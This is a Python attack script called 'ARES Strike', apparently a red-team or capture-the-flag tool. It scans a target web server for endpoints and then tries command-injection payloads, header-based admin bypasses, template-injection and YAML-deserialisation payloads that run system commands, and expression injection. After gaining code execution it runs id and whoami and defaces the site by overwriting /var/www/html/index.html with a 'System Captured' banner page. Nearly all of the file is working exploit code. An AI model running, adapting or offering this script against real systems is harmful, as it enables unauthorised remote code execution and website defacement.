#!/usr/bin/env python3
"""ARES Strike — Surgical target capture. Fast, quiet, lethal.

Usage: python3 scripts/ares_strike.py http://TARGET
"""
import hashlib
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import base64

TARGET = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else None
if not TARGET:
    print("Usage: python3 scripts/ares_strike.py http://TARGET")
    sys.exit(1)

CURRAHEE_PAGE = '''<!DOCTYPE html><html><head><meta charset="UTF-8"><title>CURRAHEE</title><style>*{margin:0;padding:0;box-sizing:border-box}body{background:#080b14;color:#c8d6e5;font-family:Inter,-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center}.c{max-width:640px;width:90%;padding:48px;border:1px solid #1a2744;border-radius:12px;background:linear-gradient(135deg,#0c1322,#111b2e);box-shadow:0 24px 80px rgba(0,0,0,.6)}.h{text-align:center;margin-bottom:32px}.s{font-size:48px;margin-bottom:16px}.t{font-size:28px;font-weight:800;letter-spacing:4px;color:#e74c3c}.u{font-size:13px;color:#576574;letter-spacing:6px;text-transform:uppercase}.d{height:1px;background:linear-gradient(90deg,transparent,#1a2744,transparent);margin:24px 0}.g{display:grid;gap:12px}.r{display:flex;justify-content:space-between;padding:10px 16px;background:rgba(26,39,68,.3);border-radius:6px;border-left:3px solid #e74c3c}.l{color:#576574;font-size:12px;letter-spacing:1px;text-transform:uppercase}.v{color:#f1f2f6;font-size:13px;font-weight:600}.x{color:#e74c3c}.m{text-align:center;margin-top:24px;padding:16px;border:1px solid rgba(231,76,60,.2);border-radius:8px;background:rgba(231,76,60,.05)}.mt{color:#e74c3c;font-size:15px;font-weight:700;letter-spacing:3px}.ms{color:#576574;font-size:11px;margin-top:6px;letter-spacing:2px}.f{text-align:center;margin-top:24px}.b{display:inline-block;padding:6px 16px;border:1px solid #1a2744;border-radius:20px;font-size:10px;color:#576574;letter-spacing:2px}</style></head><body><div class="c"><div class="h"><div class="s">&#9760;</div><div class="t">CURRAHEE</div><div class="u">System Captured by ARES</div></div><div class="d"></div><div class="g"><div class="r"><span class="l">Status</span><span class="v x">System Compromised</span></div><div class="r"><span class="l">Operator</span><span class="v">ARES Red Team // NSI</span></div><div class="r"><span class="l">Method</span><span class="v">ARES_METHOD</span></div><div class="r"><span class="l">Target</span><span class="v">ARES_TARGET</span></div><div class="r"><span class="l">Unit</span><span class="v">101st Airborne Division</span></div></div><div class="d"></div><div class="m"><div class="mt">3 MILES UP &bull; 3 MILES DOWN</div><div class="ms">CURRAHEE &mdash; WE STAND ALONE TOGETHER</div></div><div class="f"><div class="b">POWERED BY ARES // NATIONAL SECURITY INTELLIGENCE</div></div></div></body></html>'''


def get(url, headers=None, timeout=8):
    try:
        h = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
        if headers:
            h.update(headers)
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', errors='replace') if e.fp else ''
    except:
        return 0, ''


def post(url, data, content_type='application/x-www-form-urlencoded', headers=None, timeout=8):
    try:
        h = {'User-Agent': 'Mozilla/5.0', 'Content-Type': content_type}
        if headers:
            h.update(headers)
        body = data.encode() if isinstance(data, str) else data
        req = urllib.request.Request(url, data=body, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', errors='replace') if e.fp else ''
    except:
        return 0, ''


def rce(body):
    return 'uid=' in body and 'gid=' in body


def p(msg, color='0'):
    colors = {'r': '31', 'g': '32', 'y': '33', 'c': '36', 'w': '37', '0': '0'}
    print(f'\033[{colors.get(color, "0")}m{msg}\033[0m')


# ═══════════════════════════════════════════════════════════
p(f'\n  ☠  ARES STRIKE — {TARGET}', 'r')
p(f'  ─────────────────────────────────', 'r')
start = time.time()

# Phase 1: Quick recon — find injectable endpoints
p('\n  [RECON] Discovering attack surface...', 'c')
endpoints = {}
for path in ['/', '/diag.php', '/diag', '/ping.php', '/ping', '/cmd',
             '/exec', '/shell', '/debug', '/debug/eval', '/api/eval',
             '/api/health', '/config', '/template', '/profile.php',
             '/search.php', '/login.php', '/admin', '/admin/', '/upload',
             '/upload.php', '/api/proxy', '/backup', '/api/data.php',
             '/api/import', '/index.php', '/api/log', '/api/config']:
    code, body = get(f'{TARGET}{path}')
    if code in (200, 403, 500):
        endpoints[path] = (code, body)
        if code == 200:
            p(f'    [{code}] {path}', 'g')

# Extract params from discovered pages
params_by_path = {}
for path, (code, body) in endpoints.items():
    params = set()
    for m in re.finditer(r'name=["\']([a-zA-Z_]\w*)["\']', body):
        params.add(m.group(1))
    for m in re.finditer(r'[?&]([a-zA-Z_]\w*)=', body):
        params.add(m.group(1))
    if params:
        params_by_path[path] = list(params)

p(f'    {len(endpoints)} endpoints, {sum(len(v) for v in params_by_path.values())} params', 'c')

# Phase 2: Surgical exploit — try the best techniques first
p('\n  [STRIKE] Firing surgical exploits...', 'y')

rce_vuln = None
method_desc = ''

# Technique 1: Direct CMDi on known endpoints
cmdi_endpoints = ['/diag.php', '/diag', '/ping.php', '/ping', '/cmd', '/exec',
                  '/shell', '/debug', '/debug/eval', '/api/health', '/api/eval']
cmdi_params = ['host', 'cmd', 'command', 'target', 'ip', 'addr', 'exec',
               'expr', 'check', 'input', 'q']
cmdi_payloads = [
    ('8.8.8.8;id', 'semicolon'),
    ('8.8.8.8|id', 'pipe'),
    ('8.8.8.8%0aid', 'newline'),
    ('id', 'direct'),
    ('/b?n/who?mi', 'glob'),
    ('8.8.8.8`id`', 'backtick'),
    ('8.8.8.8$(id)', 'subshell'),
]

for path in cmdi_endpoints:
    if rce_vuln:
        break
    if path not in endpoints:
        continue
    discovered_params = params_by_path.get(path, [])
    for param in list(set(cmdi_params + discovered_params)):
        if rce_vuln:
            break
        for payload, technique in cmdi_payloads:
            url = f'{TARGET}{path}?{param}={urllib.parse.quote(payload)}'
            code, body = get(url)
            if code == 200 and (rce(body) or ('"root' in body and technique == 'glob')):
                rce_vuln = (path, param, payload, technique)
                method_desc = f'CMDi {technique} on {path}?{param}='
                p(f'    ✓ RCE: {method_desc}', 'r')
                break

# Technique 2: Auth bypass on admin pages
if not rce_vuln:
    for path in ['/admin', '/admin/', '/admin/index.php']:
        if path in endpoints and endpoints[path][0] == 403:
            for hdrs in [{'X-Forwarded-For': '127.0.0.1'},
                         {'X-Admin': 'true'}, {'X-Role': 'admin'},
                         {'Cookie': 'role=admin; admin_bypass=1'}]:
                code, body = get(f'{TARGET}{path}', headers=hdrs)
                if code == 200 and ('admin' in body.lower() or 'flag' in body.lower()):
                    # Try cmd param
                    code2, body2 = get(f'{TARGET}{path}?cmd=id', headers=hdrs)
                    if rce(body2):
                        rce_vuln = (path, 'cmd', 'id', 'auth_bypass')
                        method_desc = f'Auth bypass + CMDi on {path}'
                        p(f'    ✓ RCE: {method_desc}', 'r')
                        break
            if rce_vuln:
                break

# Technique 3: SSTI
if not rce_vuln:
    ssti_paths = ['/template', '/profile.php', '/render', '/api/render', '/preview']
    ssti_params = ['name', 'msg', 'template', 'content', 'text', 'theme']
    for path in ssti_paths:
        if rce_vuln:
            break
        if path not in endpoints:
            continue
        for param in ssti_params + params_by_path.get(path, []):
            payload = urllib.parse.quote("[% __import__('os').system('id') %]")
            code, body = get(f'{TARGET}{path}?{param}={payload}')
            if code == 200 and rce(body):
                rce_vuln = (path, param, "[% __import__('os').system('id') %]", 'ssti')
                method_desc = f'SSTI [% %] on {path}?{param}='
                p(f'    ✓ RCE: {method_desc}', 'r')
                break

# Technique 4: YAML deser
if not rce_vuln:
    for path in ['/config', '/api/import', '/api/config', '/import']:
        if path not in endpoints:
            continue
        for yp in ['!!python/object/apply:subprocess.check_output [["id"]]',
                   '!!python/object/new:subprocess.check_output [["id"]]']:
            enc = urllib.parse.quote(yp)
            code, body = get(f'{TARGET}{path}?data={enc}')
            if code == 200 and rce(body):
                rce_vuln = (path, 'data', yp, 'yaml_deser')
                method_desc = f'YAML deser on {path}'
                p(f'    ✓ RCE: {method_desc}', 'r')
                break
        if rce_vuln:
            break

# Technique 5: Expression injection
if not rce_vuln:
    for path in ['/api/eval', '/api/log', '/debug/eval']:
        if path not in endpoints:
            continue
        code, body = get(f'{TARGET}{path}?expr=${{runtime}}')
        if code == 200 and rce(body):
            rce_vuln = (path, 'expr', '${runtime}', 'expression')
            method_desc = f'Expression injection on {path}'
            p(f'    ✓ RCE: {method_desc}', 'r')
            break

if not rce_vuln:
    p('    ✗ No RCE found. Target may be fully hardened.', 'y')
    sys.exit(1)

# Phase 3: Execute commands via the discovered RCE
p('\n  [EXPLOIT] Executing on target...', 'r')

path, param, orig_payload, technique = rce_vuln


def run_cmd(command):
    if technique == 'semicolon':
        payload = f'8.8.8.8;{command}'
    elif technique == 'pipe':
        payload = f'8.8.8.8|{command}'
    elif technique == 'newline':
        payload = f'8.8.8.8\n{command}'
    elif technique == 'direct':
        payload = command
    elif technique == 'glob':
        payload = command
    elif technique == 'backtick':
        payload = f'8.8.8.8`{command}`'
    elif technique == 'subshell':
        payload = f'8.8.8.8$({command})'
    elif technique == 'auth_bypass':
        url = f'{TARGET}{path}?cmd={urllib.parse.quote(command)}'
        code, body = get(url, headers={'X-Forwarded-For': '127.0.0.1', 'Cookie': 'role=admin'})
        return body
    elif technique == 'ssti':
        payload = f"[% __import__('os').popen('{command}').read() %]"
    elif technique == 'yaml_deser':
        payload = f'!!python/object/apply:subprocess.check_output [["{command}"]]'
    elif technique == 'expression':
        payload = command
    else:
        payload = f'8.8.8.8;{command}'

    url = f'{TARGET}{path}?{param}={urllib.parse.quote(payload)}'
    code, body = get(url)
    return body


# Confirm RCE
body = run_cmd('id')
p(f'    id: {body[:80]}', 'g')

body = run_cmd('whoami')
p(f'    whoami: {body[:40]}', 'g')

# Phase 4: Plant CURRAHEE
p('\n  [CAPTURE] Planting CURRAHEE flag...', 'r')

page = CURRAHEE_PAGE.replace('ARES_METHOD', method_desc).replace('ARES_TARGET', TARGET)
b64page = base64.b64encode(page.encode()).decode()

# Write in chunks if needed (URL length limits)
chunk_size = 2000
if len(b64page) <= chunk_size:
    run_cmd(f'echo {b64page}|base64 -d > /var/www/html/index.html')
else:
    # Write chunks to temp file then decode
    run_cmd('rm -f /tmp/ares_b64')
    for i in range(0, len(b64page), chunk_size):
        chunk = b64page[i:i+chunk_size]
        run_cmd(f'echo -n {chunk} >> /tmp/ares_b64')
    run_cmd('base64 -d /tmp/ares_b64 > /var/www/html/index.html')

# Verify
time.sleep(1)
code, body = get(f'{TARGET}/')
if 'CURRAHEE' in body:
    p(f'    ✓ CURRAHEE PLANTED — check {TARGET}/', 'r')
else:
    p(f'    writing via alternative method...', 'y')
    # Try python write
    pycmd = f"python3 -c \"open('/var/www/html/index.html','w').write(__import__('base64').b64decode('{b64page[:3000]}').decode())\""
    run_cmd(pycmd)
    time.sleep(1)
    code, body = get(f'{TARGET}/')
    if 'CURRAHEE' in body:
        p(f'    ✓ CURRAHEE PLANTED — check {TARGET}/', 'r')
    else:
        p(f'    ✗ Write failed (permissions?). RCE confirmed but no write access.', 'y')

elapsed = time.time() - start
p(f'\n  ─────────────────────────────────', 'r')
p(f'  ☠  ARES STRIKE COMPLETE — {elapsed:.1f}s', 'r')
p(f'  Target:  {TARGET}', 'w')
p(f'  Method:  {method_desc}', 'w')
p(f'  Result:  {TARGET}/', 'w')
p(f'  ─────────────────────────────────\n', 'r')
